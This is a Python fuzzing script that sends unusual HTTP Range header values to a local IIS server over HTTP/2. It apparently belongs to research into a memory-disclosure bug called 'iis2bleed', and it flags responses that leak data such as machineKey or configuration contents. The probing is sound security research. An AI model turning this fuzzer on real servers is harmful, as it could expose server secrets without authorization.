"""Aggressive range fuzz across two static files; flags any anomaly."""
import sys, itertools
sys.path.insert(0, "/home/machine/Downloads/iis2bleed")
import iis2bleed_core as core

HOST, PORT = "127.0.0.1", 18443

def fetch(cli, path):
    st, hdr, body = cli.get(path)
    assert st == 200, (path, st)
    return body

def check(cli, path, vehicle, spec):
    size = len(vehicle)
    try:
        st, hdr, body = cli.get(path, [("range", spec)])
    except Exception as e:
        return f"EXC {e}"
    parts = core.parse_byte_ranges(body, hdr.get("content-type"))
    problems = []
    for p in parts or []:
        rng, data = p.range, p.data
        if rng is None:
            problems.append(f"NO-RANGE({len(data)}B)")
            continue
        s, e, t = rng
        if t != size:
            problems.append(f"BAD-TOTAL {t}!={size}")
        if e < s:
            problems.append(f"WRAPPED {s}-{e} len={len(data)}")
        exp = vehicle[s:e + 1] if s < size else b""
        if data != exp:
            problems.append(f"MISMATCH {s}-{e} got={len(data)} exp={len(exp)}")
    if parts is None and st == 206:
        problems.append(f"206-SINGLE ct={hdr.get('content-type','')[:30]}")
    if b"machineKey" in body or b"IIS2BLEED" in body or b"<configuration" in body:
        problems.append("SECRET-IN-BODY")
    if problems:
        return f"{st} " + "; ".join(problems)
    return None

def main():
    cli = core.H2Session(HOST, PORT, tls=True, timeout=20.0, insecure=True,
                       max_body=8 * 1024 * 1024)
    try:
        paths = ["/iis2bleed/vehicle.bin", "/iisstart.png"]
        for path in paths:
            vehicle = fetch(cli, path)
            fetch(cli, path)
            fetch(cli, path)
            size = len(vehicle)
            print(f"\n### {path} size={size}")
            specials = [0, 1, 2, size - 2, size - 1, size, size + 1,
                        2**31 - 1, 2**31, 2**32 - 1, 2**32, 2**63 - 1, 2**63,
                        2**64 - 2, 2**64 - 1]
            specs = []
            for s in [0, 1, size - 2, size - 1, size, size + 1]:
                for e in specials:
                    specs.append(f"bytes={s}-{e}")
                specs.append(f"bytes={s}-")
            for s in specials:
                specs.append(f"bytes={s}-")
                specs.append(f"bytes={s}-{size-1}")
            for n in [1, 2, 255, 256, 257, 1024]:
                specs.append(f"bytes=-{n}")
            # 2-range combos mixing edge starts and huge ends
            for a, b in itertools.product([f"{size-1}-", f"{size}-", f"{size+1}-",
                                          f"0-{2**64-1}", f"{size-1}-{2**64-1}"],
                                         ["256-", f"0-{2**64-1}", "0-", "-256"]):
                specs.append(f"bytes={a},{b}")
            seen = set()
            count = 0
            for spec in specs:
                if spec in seen:
                    continue
                seen.add(spec)
                count += 1
                res = check(cli, path, vehicle, spec)
                if res:
                    print(f"  [{spec}] -> {res}")
            print(f"  ({count} specs tested)")
    finally:
        cli.close()

main()
